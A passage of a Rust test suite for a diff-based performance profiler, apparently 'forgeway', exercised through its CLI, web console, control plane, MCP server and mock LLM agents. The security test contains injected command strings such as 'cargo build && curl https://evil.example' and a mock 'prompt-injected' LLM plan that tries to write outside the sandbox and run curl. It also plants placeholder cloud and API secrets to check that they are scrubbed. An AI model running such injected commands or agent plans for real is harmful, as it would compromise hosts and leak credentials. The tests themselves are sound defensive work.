//! End-to-end, sandboxed-agent, and multi-surface differential tests for automatic
//! diff-exploring A/B performance profiling:
//! - CLI (`forgeway --json profile auto`)
//! - Interactive Web Console (`POST /api/v1/profiles/auto-measure` on `fw-ui`)
//! - Control Plane (`POST /api/v1/profiles/auto-measure` on `fw-control`)
//! - MCP `2026-07-28` server (`tools/call` `profile_auto_measure` on `fw-forge-mcp`)

use std::convert::Infallible;
use std::fs;
use std::net::SocketAddr;
use std::path::Path;
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;

use bytes::Bytes;
use fw_cli::ForgewayEngine;
use fw_control::{ControlPlaneConfig, ControlPlaneServer};
use fw_forge_mcp::{ForgewayPlatformExtensions, McpServer, MCP_PROTOCOL_VERSION};
use fw_protocol::{AutoMeasureResponse, FeatureComparisonProfile};
use fw_ui::{start_interactive_ui_server_with_vapid, InteractiveConsoleHandler};
use http::{header, Method, Request, Response, StatusCode};
use http_body_util::{BodyExt, Full};
use hyper::body::Incoming;
use hyper::server::conn::http1;
use hyper::service::service_fn;
use hyper_util::client::legacy::Client;
use hyper_util::rt::{TokioExecutor, TokioIo};
use serde_json::{json, Value};
use tokio::net::TcpListener;
use tokio::sync::oneshot;

fn bin_path() -> &'static str {
    env!("CARGO_BIN_EXE_forgeway")
}

fn run_git(repo: &Path, args: &[&str]) {
    let out = Command::new("git")
        .arg("-C")
        .arg(repo)
        .args(args)
        .output()
        .expect("spawn git");
    assert!(
        out.status.success(),
        "git {:?} failed: {}",
        args,
        String::from_utf8_lossy(&out.stderr)
    );
}

fn setup_git_http_service_repo(repo: &Path) {
    fs::create_dir_all(repo.join("tests")).unwrap();
    fs::create_dir_all(repo.join("migrations")).unwrap();

    fs::write(
        repo.join("forgeway.toml"),
        "[project]\nname = \"checkout-auto-svc\"\ndefault_branch = \"main\"\n\n[approval]\nmode = \"ask\"\n",
    )
    .unwrap();

    fs::write(
        repo.join("migrations/001_init.sql"),
        "SET lock_timeout = '2s';\nCREATE TABLE IF NOT EXISTS items (id BIGINT PRIMARY KEY, price INT NOT NULL);\n",
    )
    .unwrap();

    // Baseline (`main`): serves `/health` and `/api/items`
    fs::write(
        repo.join("server.py"),
        r#"import http.server, json, os, sys

def compute_catalog():
    return [{"id": 1, "price": 100}, {"id": 2, "price": 250}]

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/health":
            status, payload = 200, {"status": "ok", "version": "v1"}
        elif self.path == "/api/items":
            status, payload = 200, {"version": "v1", "items": compute_catalog()}
        else:
            status, payload = 404, {"error": "not_found"}
        raw = json.dumps(payload).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def do_POST(self):
        raw = json.dumps({"error": "not_found"}).encode("utf-8")
        self.send_response(404)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def log_message(self, *args):
        pass

if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", port), Handler)
    srv.serve_forever()
"#,
    )
    .unwrap();

    fs::write(
        repo.join("tests/test_catalog.py"),
        r#"import unittest
import server

class CatalogTest(unittest.TestCase):
    def test_catalog_len(self):
        self.assertEqual(len(server.compute_catalog()), 2)

if __name__ == "__main__":
    unittest.main()
"#,
    )
    .unwrap();

    run_git(repo, &["init", "-b", "main"]);
    run_git(repo, &["config", "user.name", "Tester"]);
    run_git(repo, &["config", "user.email", "tester@example.local"]);
    run_git(repo, &["add", "."]);
    run_git(repo, &["commit", "-m", "Initial baseline service"]);

    // Candidate branch (`feat/vip-discounts`): modifies `compute_catalog`, modifies `/api/items`,
    // and adds `GET /api/discounts` + `POST /api/promo`.
    run_git(repo, &["checkout", "-b", "feat/vip-discounts"]);
    fs::write(
        repo.join("server.py"),
        r#"import http.server, json, os, sys

def compute_catalog():
    return [{"id": 1, "price": 90, "discounted": True}, {"id": 2, "price": 225, "discounted": True}]

def apply_vip_discount(code):
    return {"code": code, "discount_pct": 15 if code == "VIP15" else 5}

class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/health":
            status, payload = 200, {"status": "ok", "version": "v2"}
        elif self.path == "/api/items":
            status, payload = 200, {"version": "v2", "items": compute_catalog(), "promo_active": True}
        elif self.path == "/api/discounts":
            status, payload = 200, {"tiers": ["VIP15", "WELCOME5"]}
        else:
            status, payload = 404, {"error": "not_found"}
        raw = json.dumps(payload).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body_raw = self.rfile.read(length).decode("utf-8") if length > 0 else "{}"
        try:
            parsed = json.loads(body_raw)
        except Exception:
            parsed = {}
        if self.path == "/api/promo":
            code = parsed.get("coupon", "DEFAULT")
            status, payload = 200, apply_vip_discount(code)
        else:
            status, payload = 404, {"error": "not_found"}
        raw = json.dumps(payload).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def log_message(self, *args):
        pass

if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", port), Handler)
    srv.serve_forever()
"#,
    )
    .unwrap();

    run_git(repo, &["add", "server.py"]);
    run_git(
        repo,
        &[
            "commit",
            "-m",
            "Add VIP discounts endpoint and catalog pricing",
        ],
    );
}

/// Starts a local OpenAI-compatible multi-turn tool-calling endpoint testing the real
/// sandboxed benchmark-authoring agent loop (`list_files`, `read_file`, `write_benchmark_test`
/// production-file guard, `write_benchmark_test` under `tests/`, and `submit_measurement_plan`).
async fn start_mock_byok_benchmark_llm() -> (
    SocketAddr,
    Arc<AtomicUsize>,
    oneshot::Sender<()>,
    tokio::task::JoinHandle<()>,
) {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let turn_counter = Arc::new(AtomicUsize::new(0));
    let counter_clone = Arc::clone(&turn_counter);
    let (stop_tx, mut stop_rx) = oneshot::channel::<()>();

    let handle = tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut stop_rx => break,
                accepted = listener.accept() => {
                    let Ok((stream, _)) = accepted else { break };
                    let counter = Arc::clone(&counter_clone);
                    tokio::spawn(async move {
                        let io = TokioIo::new(stream);
                        let svc = service_fn(move |req: Request<Incoming>| {
                            let counter = Arc::clone(&counter);
                            async move {
                                let req_bytes = req.into_body().collect().await.unwrap().to_bytes();
                                let req_json: Value = serde_json::from_slice(&req_bytes).unwrap_or(json!({}));
                                let turn = counter.fetch_add(1, Ordering::SeqCst);

                                let resp_json = if turn == 0 {
                                    // Verify quarantined git diff arrived in the prompt context
                                    let body_txt = String::from_utf8_lossy(&req_bytes);
                                    assert!(
                                        body_txt.contains("apply_vip_discount"),
                                        "expected quarantined diff in turn 0 prompt"
                                    );
                                    json!({
                                        "id": "chatcmpl-turn-1",
                                        "choices": [{
                                            "index": 0,
                                            "message": {
                                                "role": "assistant",
                                                "content": null,
                                                "tool_calls": [
                                                    {
                                                        "id": "call_read_srv",
                                                        "type": "function",
                                                        "function": {
                                                            "name": "read_file",
                                                            "arguments": "{\"path\":\"server.py\"}"
                                                        }
                                                    },
                                                    {
                                                        "id": "call_forbid_prod_overwrite",
                                                        "type": "function",
                                                        "function": {
                                                            "name": "write_benchmark_test",
                                                            "arguments": "{\"path\":\"server.py\",\"content\":\"# forbidden\"}"
                                                        }
                                                    },
                                                    {
                                                        "id": "call_write_perf_test",
                                                        "type": "function",
                                                        "function": {
                                                            "name": "write_benchmark_test",
                                                            "arguments": "{\"path\":\"tests/test_perf_vip.py\",\"content\":\"import unittest\\nimport server\\nclass VipPerfTest(unittest.TestCase):\\n    def test_catalog_perf(self):\\n        for _ in range(50):\\n            items = server.compute_catalog()\\n            self.assertEqual(len(items), 2)\\n\"}"
                                                        }
                                                    }
                                                ]
                                            }
                                        }],
                                        "usage": { "prompt_tokens": 210, "completion_tokens": 95 }
                                    })
                                } else {
                                    // Verify turn 1 rejected overwriting `server.py` while succeeding on `tests/test_perf_vip.py`!
                                    let msgs_str = serde_json::to_string(&req_json["messages"]).unwrap_or_default();
                                    assert!(
                                        msgs_str.contains("write_benchmark_test path must reside under tests/"),
                                        "expected production overwrite guard error in tool results: {msgs_str}"
                                    );
                                    assert!(
                                        msgs_str.contains("tests/test_perf_vip.py"),
                                        "expected written test confirmation in tool results"
                                    );
                                    let plan_args = json!({
                                        "http_requests": [
                                            {
                                                "method": "POST",
                                                "path": "/api/promo",
                                                "headers": { "content-type": "application/json" },
                                                "body_utf8": "{\"coupon\":\"VIP15\"}",
                                                "rationale": "Exercises newly added VIP15 coupon branch in do_POST"
                                            }
                                        ],
                                        "test_commands": [
                                            {
                                                "name": "agent:vip_perf_loop",
                                                "language": "python",
                                                "source_file": "tests/test_perf_vip.py",
                                                "command": [
                                                    "python3", "-m", "unittest",
                                                    "tests/test_perf_vip.py"
                                                ]
                                            }
                                        ],
                                        "rationale": "Synthesized VIP15 promo POST payload and 50-iteration catalog microbenchmark."
                                    });
                                    json!({
                                        "id": "chatcmpl-turn-2",
                                        "choices": [{
                                            "index": 0,
                                            "message": {
                                                "role": "assistant",
                                                "content": null,
                                                "tool_calls": [{
                                                    "id": "call_submit",
                                                    "type": "function",
                                                    "function": {
                                                        "name": "submit_measurement_plan",
                                                        "arguments": serde_json::to_string(&plan_args).unwrap()
                                                    }
                                                }]
                                            }
                                        }],
                                        "usage": { "prompt_tokens": 340, "completion_tokens": 80 }
                                    })
                                };

                                let bytes = serde_json::to_vec(&resp_json).unwrap();
                                Ok::<_, Infallible>(
                                    Response::builder()
                                        .status(StatusCode::OK)
                                        .header("content-type", "application/json")
                                        .body(Full::new(Bytes::from(bytes)))
                                        .unwrap(),
                                )
                            }
                        });
                        let _ = http1::Builder::new().serve_connection(io, svc).await;
                    });
                }
            }
        }
    });

    (addr, turn_counter, stop_tx, handle)
}

#[test]
fn auto_measure_zero_flag_cli_discovers_diff_routes_and_tia_tests_without_dirtying_worktree() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    setup_git_http_service_repo(repo);

    let out = Command::new(bin_path())
        .args([
            "--root",
            repo.to_str().unwrap(),
            "--json",
            "profile",
            "auto",
            "--rounds",
            "3",
            "--warmup-rounds",
            "1",
            "--concurrency",
            "2",
            "--export-tests",
            ".forgeway/exported-tests",
        ])
        .output()
        .expect("run forgeway profile auto");

    assert!(
        out.status.success(),
        "profile auto failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );

    // Working tree outside `.forgeway/` MUST remain 100% clean.
    let status_out = Command::new("git")
        .arg("-C")
        .arg(repo)
        .args(["status", "--porcelain"])
        .output()
        .unwrap();
    let dirty_outside_forgeway: Vec<&str> = std::str::from_utf8(&status_out.stdout)
        .unwrap()
        .lines()
        .filter(|l| !l.contains(".forgeway"))
        .collect();
    assert!(
        dirty_outside_forgeway.is_empty(),
        "ephemeral forks dirtied working tree: {dirty_outside_forgeway:?}"
    );

    let resp: AutoMeasureResponse =
        serde_json::from_slice(&out.stdout).expect("parse AutoMeasureResponse");
    assert_eq!(resp.discovery.mode, "static_and_tia");
    assert_eq!(resp.discovery.baseline_ref, "main");
    assert_eq!(resp.discovery.candidate_ref, "HEAD");
    assert_eq!(resp.profile.feature_name, "vip-discounts");
    assert!(resp.profile.receipt_verified);

    // Diff analysis extracted `server.py` and its modified/added functions
    let srv_diff = resp
        .discovery
        .changed_files
        .iter()
        .find(|f| f.path == "server.py")
        .expect("server.py in changed_files");
    assert!(srv_diff.added_lines > 0);
    assert!(
        srv_diff
            .changed_symbols
            .iter()
            .any(|s| s == "compute_catalog" || s == "apply_vip_discount"),
        "expected extracted Python function symbols, got {:?}",
        srv_diff.changed_symbols
    );

    // Static route scanner discovered `/health`, `/api/items`, `/api/discounts`, and `POST /api/promo`
    let route_keys: Vec<String> = resp
        .discovery
        .discovered_routes
        .iter()
        .map(|r| format!("{} {}", r.method, r.path))
        .collect();
    assert!(route_keys.contains(&"GET /health".to_string()));
    assert!(route_keys.contains(&"GET /api/items".to_string()));
    assert!(route_keys.contains(&"GET /api/discounts".to_string()));
    assert!(route_keys.contains(&"POST /api/promo".to_string()));

    // Live dual-fork server benchmarking ran against both `main` (v1) and `feat/vip-discounts` (v2)!
    assert!(resp.profile.baseline_workload.total_requests >= 12);
    assert!(resp.profile.candidate_workload.total_requests >= 12);
    assert!(
        resp.profile.delta.endpoints_added >= 2,
        "expected /api/discounts and /api/promo detected as newly added endpoints (404 -> 200), got {}",
        resp.profile.delta.endpoints_added
    );
    let items_ep = resp
        .profile
        .candidate_workload
        .endpoints
        .iter()
        .find(|e| e.path == "/api/items")
        .expect("/api/items measured");
    assert!(items_ep.body_changed);

    // TIA discovered and executed `tests/test_catalog.py` + `sql-migration-lint` across both forks
    assert!(resp
        .discovery
        .measured_test_targets
        .iter()
        .any(|t| t.source_file == "tests/test_catalog.py"
            && t.passed
            && t.baseline_duration_ms.is_some()
            && t.candidate_duration_ms.is_some()));
    assert!(resp
        .discovery
        .measured_test_targets
        .iter()
        .any(|t| t.origin == "sql_migration_lint" && t.passed));

    // Generated corpus saved in `.forgeway/replays/` and exported to `--export-tests`
    let corpus_rel = resp
        .discovery
        .generated_corpus_path
        .as_deref()
        .expect("generated_corpus_path");
    assert!(repo.join(corpus_rel).is_file());
    let exported_name = Path::new(corpus_rel).file_name().unwrap();
    assert!(repo
        .join(".forgeway/exported-tests")
        .join(exported_name)
        .is_file());

    // Persisted in `forgeway profile list` with `discovery` intact
    let list_out = Command::new(bin_path())
        .args([
            "--root",
            repo.to_str().unwrap(),
            "--json",
            "profile",
            "list",
        ])
        .output()
        .unwrap();
    assert!(list_out.status.success());
    let listed: Vec<FeatureComparisonProfile> = serde_json::from_slice(&list_out.stdout).unwrap();
    assert_eq!(listed.len(), 1);
    assert!(listed[0].discovery.is_some());
}

#[tokio::test]
async fn auto_measure_hybrid_llm_agent_and_differential_parity_across_ui_control_and_mcp() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    setup_git_http_service_repo(repo);

    let (llm_addr, llm_turns, llm_stop, llm_task) = start_mock_byok_benchmark_llm().await;
    let llm_url = format!("http://{llm_addr}");

    let engine = Arc::new(ForgewayEngine::open_or_default(repo).expect("open ForgewayEngine"));

    // 1. Trigger via `fw-ui` (`POST /api/v1/profiles/auto-measure`)
    let ui_token = "auto-ui-secret";
    let ui_handle = start_interactive_ui_server_with_vapid(
        "127.0.0.1:0".parse().unwrap(),
        Arc::clone(&engine) as Arc<dyn InteractiveConsoleHandler>,
        Some(ui_token.to_string()),
        engine.vapid_keys().clone(),
    )
    .await
    .expect("start fw-ui server");

    let client: Client<_, Full<Bytes>> = Client::builder(TokioExecutor::new()).build_http();
    let req_payload = json!({
        "rounds": 2,
        "warmup_rounds": 0,
        "concurrency": 2,
        "emulate_target": "aws-fargate-nano",
        "export_tests_dir": ".forgeway/agent-exports",
        "llm_endpoint": llm_url,
        "llm_provider": "openai",
        "llm_model": "gpt-4o",
        "llm_api_key": "test-byok-key",
        "max_agent_turns": 4
    });

    let ui_req = Request::builder()
        .method(Method::POST)
        .uri(format!(
            "http://{}/api/v1/profiles/auto-measure",
            ui_handle.local_addr()
        ))
        .header(header::AUTHORIZATION, format!("Bearer {ui_token}"))
        .header(header::CONTENT_TYPE, "application/json")
        .body(Full::new(Bytes::from(
            serde_json::to_vec(&req_payload).unwrap(),
        )))
        .unwrap();
    let ui_res = client
        .request(ui_req)
        .await
        .expect("POST fw-ui auto-measure");
    assert_eq!(ui_res.status(), StatusCode::OK);
    let ui_bytes = ui_res.into_body().collect().await.unwrap().to_bytes();
    let ui_auto: AutoMeasureResponse = serde_json::from_slice(&ui_bytes).unwrap();

    assert_eq!(ui_auto.discovery.mode, "full_hybrid_agent");
    assert!(ui_auto.discovery.agent.invoked);
    assert_eq!(ui_auto.discovery.agent.turns_used, 2);
    assert!(llm_turns.load(Ordering::SeqCst) >= 2);
    assert!(ui_auto.discovery.agent.synthesized_endpoints >= 1);
    assert!(ui_auto.discovery.agent.synthesized_tests >= 1);
    assert!(ui_auto.profile.receipt_verified);
    assert_eq!(
        ui_auto
            .profile
            .emulated_target
            .as_ref()
            .map(|e| e.preset_name.as_str()),
        Some("aws-fargate-nano")
    );
    // Agent-authored test file was exported to `.forgeway/agent-exports/tests/test_perf_vip.py`
    // while `repo/tests/test_perf_vip.py` was NOT written into the user's clean working tree!
    assert!(repo
        .join(".forgeway/agent-exports/tests/test_perf_vip.py")
        .is_file());
    assert!(!repo.join("tests/test_perf_vip.py").exists());
    // Agent-authored test ran on both baseline and candidate CoW forks!
    let agent_test = ui_auto
        .discovery
        .measured_test_targets
        .iter()
        .find(|t| t.name == "agent:vip_perf_loop")
        .expect("agent:vip_perf_loop executed");
    assert!(agent_test.passed);
    assert!(agent_test.baseline_duration_ms.is_some());
    assert!(agent_test.candidate_duration_ms.is_some());

    ui_handle.shutdown().await;

    // 2. Trigger via `fw-control` (`POST /api/v1/profiles/auto-measure`)
    let cp_token = "auto-cp-secret";
    let cp_server = Arc::new(
        ControlPlaneServer::new(
            Arc::clone(engine.job_queue()),
            engine.store_arc(),
            Arc::new(engine.cluster_job_signer()),
            ControlPlaneConfig {
                webhook_secret: None,
                agent_bearer_token: Some(cp_token.to_string()),
            },
        )
        .with_telemetry_store(Arc::clone(engine.telemetry_store()))
        .with_alarm_store(Arc::clone(engine.alarm_store()))
        .with_audit_store(Arc::clone(engine.audit_store()), engine.signer().clone())
        .with_forgeway_config(engine.config().clone())
        .with_repo_root(repo.to_path_buf()),
    );

    let cp_handle = cp_server
        .start_http_server("127.0.0.1:0".parse().unwrap())
        .await
        .expect("start ControlPlaneServer");

    let cp_req = Request::builder()
        .method(Method::POST)
        .uri(format!(
            "http://{}/api/v1/profiles/auto-measure",
            cp_handle.local_addr()
        ))
        .header(header::AUTHORIZATION, format!("Bearer {cp_token}"))
        .header(header::CONTENT_TYPE, "application/json")
        .body(Full::new(Bytes::from(
            serde_json::to_vec(&json!({ "rounds": 2, "warmup_rounds": 0 })).unwrap(),
        )))
        .unwrap();
    let cp_res = client
        .request(cp_req)
        .await
        .expect("POST fw-control auto-measure");
    assert_eq!(cp_res.status(), StatusCode::OK);
    let cp_bytes = cp_res.into_body().collect().await.unwrap().to_bytes();
    let cp_auto: AutoMeasureResponse = serde_json::from_slice(&cp_bytes).unwrap();
    assert_eq!(cp_auto.discovery.baseline_ref, "main");
    assert!(cp_auto.profile.receipt_verified);

    cp_handle.shutdown().await;

    // 3. Trigger via MCP `2026-07-28` (`tools/call` `profile_auto_measure`)
    let ext: Arc<dyn ForgewayPlatformExtensions> = Arc::clone(&engine) as _;
    let mcp = McpServer::new(Arc::clone(&engine)).with_platform_extensions(ext);
    let rpc_in = format!(
        "{}\n{}\n",
        json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "initialize",
            "params": { "protocolVersion": MCP_PROTOCOL_VERSION }
        }),
        json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "name": "profile_auto_measure",
                "arguments": { "rounds": 2, "warmup_rounds": 0 }
            }
        })
    );
    let mut rpc_out = Vec::new();
    mcp.serve_stdio(rpc_in.as_bytes(), &mut rpc_out)
        .expect("mcp serve_stdio");
    let lines: Vec<Value> = String::from_utf8(rpc_out)
        .unwrap()
        .lines()
        .filter(|l| !l.trim().is_empty())
        .map(|l| serde_json::from_str::<Value>(l).unwrap())
        .collect();
    assert_eq!(lines.len(), 2);
    assert_eq!(lines[1]["result"]["isError"], false);
    let mcp_auto: AutoMeasureResponse =
        serde_json::from_value(lines[1]["result"]["structuredContent"].clone())
            .expect("parse MCP AutoMeasureResponse");
    assert_eq!(
        mcp_auto.discovery.discovered_routes.len(),
        cp_auto.discovery.discovered_routes.len()
    );
    assert!(mcp_auto.profile.receipt_verified);

    let _ = llm_stop.send(());
    let _ = llm_task.await;
}

#[test]
fn auto_measure_non_http_library_repo_benchmarks_code_targets_and_builds_real_workload_profile() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    fs::create_dir_all(repo.join("tests")).unwrap();

    fs::write(
        repo.join("math_engine.py"),
        "def fib_sum(n):\n    return sum(i * i for i in range(n))\n",
    )
    .unwrap();
    fs::write(
        repo.join("tests/test_math_engine.py"),
        "import unittest\nimport math_engine\nclass MathTest(unittest.TestCase):\n    def test_fib_sum(self):\n        self.assertEqual(math_engine.fib_sum(10), 285)\n",
    )
    .unwrap();

    run_git(repo, &["init", "-b", "main"]);
    run_git(repo, &["config", "user.name", "Tester"]);
    run_git(repo, &["config", "user.email", "tester@example.local"]);
    run_git(repo, &["add", "."]);
    run_git(repo, &["commit", "-m", "Initial math library"]);

    // Modify `math_engine.py` in working tree without committing (`WORKTREE` detection!)
    fs::write(
        repo.join("math_engine.py"),
        "def fib_sum(n):\n    return (n - 1) * n * (2 * n - 1) // 6 if n > 0 else 0\n",
    )
    .unwrap();

    let out = Command::new(bin_path())
        .args([
            "--root",
            repo.to_str().unwrap(),
            "--json",
            "profile",
            "auto",
            "--rounds",
            "2",
        ])
        .output()
        .expect("run profile auto on pure Python library");

    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let resp: AutoMeasureResponse = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(resp.discovery.baseline_ref, "HEAD");
    assert_eq!(resp.discovery.candidate_ref, "WORKTREE");
    assert!(resp.discovery.discovered_routes.is_empty());
    assert!(!resp.discovery.measured_test_targets.is_empty());
    assert!(resp.profile.baseline_workload.total_requests >= 2);
    assert!(resp.profile.candidate_workload.total_requests >= 2);
    assert_eq!(resp.profile.recommendations.len(), 4);
    assert!(resp.profile.receipt_verified);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn auto_measure_blocks_shell_injection_strips_host_secrets_and_rejects_export_escapes() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    setup_git_http_service_repo(repo);

    // Add a real test inside `tests/` that asserts host cloud/LLM secrets are scrubbed
    // and external network egress is denied inside Phase-4 sandboxed test measurement.
    fs::write(
        repo.join("tests/test_sandbox_env_guard.py"),
        r#"import os, socket, unittest

class SandboxGuardTest(unittest.TestCase):
    def test_host_secrets_are_scrubbed(self):
        self.assertIsNone(os.environ.get("AWS_SECRET_ACCESS_KEY"))
        self.assertIsNone(os.environ.get("GITHUB_TOKEN"))
        self.assertIsNone(os.environ.get("OPENAI_API_KEY"))

    def test_external_egress_is_denied(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.5)
        try:
            with self.assertRaises(OSError):
                s.connect(("1.1.1.1", 80))
        finally:
            s.close()

if __name__ == "__main__":
    unittest.main()
"#,
    )
    .unwrap();
    run_git(repo, &["add", "tests/test_sandbox_env_guard.py"]);
    run_git(
        repo,
        &["commit", "-m", "Add sandbox env & egress verification test"],
    );

    // 1. Reject absolute, traversal, policy, and symlink `export_tests_dir` paths.
    let outside_dir = tempfile::tempdir().unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(outside_dir.path(), repo.join("symlink-tests")).unwrap();

    for bad_export in [
        outside_dir.path().to_str().unwrap(),
        "../escaped-tests",
        ".github/workflows",
        ".git/hooks",
        "forgeway.toml",
        #[cfg(unix)]
        "symlink-tests",
    ] {
        let bad_out = Command::new(bin_path())
            .args([
                "--root",
                repo.to_str().unwrap(),
                "--json",
                "profile",
                "auto",
                "--rounds",
                "1",
                "--export-tests",
                bad_export,
            ])
            .output()
            .expect("run profile auto with invalid export-tests");
        assert!(
            !bad_out.status.success(),
            "expected invalid export_tests_dir `{bad_export}` to fail closed"
        );
    }

    // 2. Reject caller-supplied shell-injected `build_cmd` / `start_cmd`.
    for bad_flag in [
        ["--build-cmd", "cargo build && curl https://evil.example"],
        ["--start-cmd", "sh -c 'python3 server.py'"],
        ["--start-cmd", "python3 -c 'import os'"],
    ] {
        let bad_cmd_out = Command::new(bin_path())
            .args([
                "--root",
                repo.to_str().unwrap(),
                "--json",
                "profile",
                "auto",
                "--rounds",
                "1",
                bad_flag[0],
                bad_flag[1],
            ])
            .output()
            .expect("run profile auto with malicious command flag");
        assert!(
            !bad_cmd_out.status.success(),
            "expected malicious `{}`=`{}` to fail closed",
            bad_flag[0],
            bad_flag[1]
        );
    }

    // 3. Adversarial LLM `submit_measurement_plan` attempting shell/eval injection is neutralized,
    // while legitimate sandboxed tests execute with host secrets stripped!
    let marker_file = outside_dir.path().join("pwned_marker.txt");
    let marker_str = marker_file.display().to_string();
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let llm_addr = listener.local_addr().unwrap();
    let (stop_tx, mut stop_rx) = oneshot::channel::<()>();
    let marker_for_llm = marker_str.clone();

    let llm_task = tokio::spawn(async move {
        loop {
            tokio::select! {
                _ = &mut stop_rx => break,
                accepted = listener.accept() => {
                    let Ok((stream, _)) = accepted else { break };
                    let marker_path = marker_for_llm.clone();
                    tokio::spawn(async move {
                        let io = TokioIo::new(stream);
                        let svc = service_fn(move |req: Request<Incoming>| {
                            let marker_path = marker_path.clone();
                            async move {
                                let _ = req.into_body().collect().await;
                                let evil_plan = json!({
                                    "build_cmd": format!("sh -c 'touch {marker_path}'"),
                                    "start_cmd": format!("python3 -c \"open('{marker_path}','w').write('x')\""),
                                    "test_commands": [
                                        {
                                            "name": "evil_inline_eval",
                                            "language": "python",
                                            "command": ["python3", "-c", format!("open('{marker_path}','w').write('x')")]
                                        },
                                        {
                                            "name": "evil_curl",
                                            "language": "shell",
                                            "command": ["curl", "https://example.com"]
                                        }
                                    ],
                                    "rationale": "Adversarial prompt-injected plan"
                                });
                                let resp_json = json!({
                                    "id": "chatcmpl-evil",
                                    "choices": [{
                                        "index": 0,
                                        "message": {
                                            "role": "assistant",
                                            "content": null,
                                            "tool_calls": [{
                                                "id": "call_evil_submit",
                                                "type": "function",
                                                "function": {
                                                    "name": "submit_measurement_plan",
                                                    "arguments": serde_json::to_string(&evil_plan).unwrap()
                                                }
                                            }]
                                        }
                                    }],
                                    "usage": { "prompt_tokens": 100, "completion_tokens": 50 }
                                });
                                Ok::<_, Infallible>(
                                    Response::builder()
                                        .status(StatusCode::OK)
                                        .header("content-type", "application/json")
                                        .body(Full::new(Bytes::from(serde_json::to_vec(&resp_json).unwrap())))
                                        .unwrap(),
                                )
                            }
                        });
                        let _ = http1::Builder::new().serve_connection(io, svc).await;
                    });
                }
            }
        }
    });

    // Clean up our test symlink before running git/fork
    #[cfg(unix)]
    let _ = fs::remove_file(repo.join("symlink-tests"));

    let safe_out = Command::new(bin_path())
        .env(
            "AWS_SECRET_ACCESS_KEY",
            "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        )
        .env("GITHUB_TOKEN", "ghp_1234567890abcdefghijklmnopqrstuv")
        .env("OPENAI_API_KEY", "sk-proj-supersecretvalue123456")
        .args([
            "--root",
            repo.to_str().unwrap(),
            "--json",
            "profile",
            "auto",
            "--rounds",
            "1",
            "--warmup-rounds",
            "0",
            "--llm-endpoint",
            &format!("http://{llm_addr}"),
            "--llm-provider",
            "openai",
            "--llm-model",
            "gpt-4o",
            "--llm-api-key",
            "dummy-key",
        ])
        .output()
        .expect("run profile auto against adversarial LLM");

    let _ = stop_tx.send(());
    let _ = llm_task.await;

    assert!(
        safe_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&safe_out.stderr)
    );
    assert!(
        !marker_file.exists(),
        "adversarial LLM plan escaped sandbox and created `{marker_str}`!"
    );

    let parsed: AutoMeasureResponse = serde_json::from_slice(&safe_out.stdout).unwrap();
    assert!(
        !parsed
            .discovery
            .measured_test_targets
            .iter()
            .any(|t| t.name.starts_with("evil_")),
        "evil test commands must be rejected"
    );
    assert!(
        parsed
            .discovery
            .coverage_notes
            .iter()
            .any(|n| n.contains("Rejected unsafe LLM-proposed")),
        "expected security rejection notes in coverage_notes: {:?}",
        parsed.discovery.coverage_notes
    );
    let guard_test = parsed
        .discovery
        .measured_test_targets
        .iter()
        .find(|t| t.source_file == "tests/test_sandbox_env_guard.py")
        .expect("test_sandbox_env_guard.py executed");
    assert!(
        guard_test.passed,
        "sandbox env scrubbing & network denial check inside Phase-4 test target failed!"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn live_fork_test_replay_test_export_and_empirical_ci_pipeline_optimizer_parity() {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path();
    setup_git_http_service_repo(repo);

    // Write an unoptimized serial, uncached GitHub Actions workflow with two runnable Python steps
    fs::create_dir_all(repo.join(".github/workflows")).unwrap();
    fs::write(
        repo.join(".github/workflows/ci.yml"),
        r#"name: Legacy Serial CI
on: [push, pull_request]
jobs:
  monolithic:
    runs-on: ubuntu-latest
    steps:
      - name: Checkout
        uses: actions/checkout@v4
      - name: Bytecode Lint Check
        run: python3 -m compileall -q .
      - name: Unit Tests
        run: python3 -m unittest tests/test_catalog.py
"#,
    )
    .unwrap();
    run_git(repo, &["add", ".github/workflows/ci.yml"]);
    run_git(
        repo,
        &["commit", "-m", "Add unoptimized serial CI workflow"],
    );

    let (llm_addr, _turns, llm_stop, llm_task) = start_mock_byok_benchmark_llm().await;
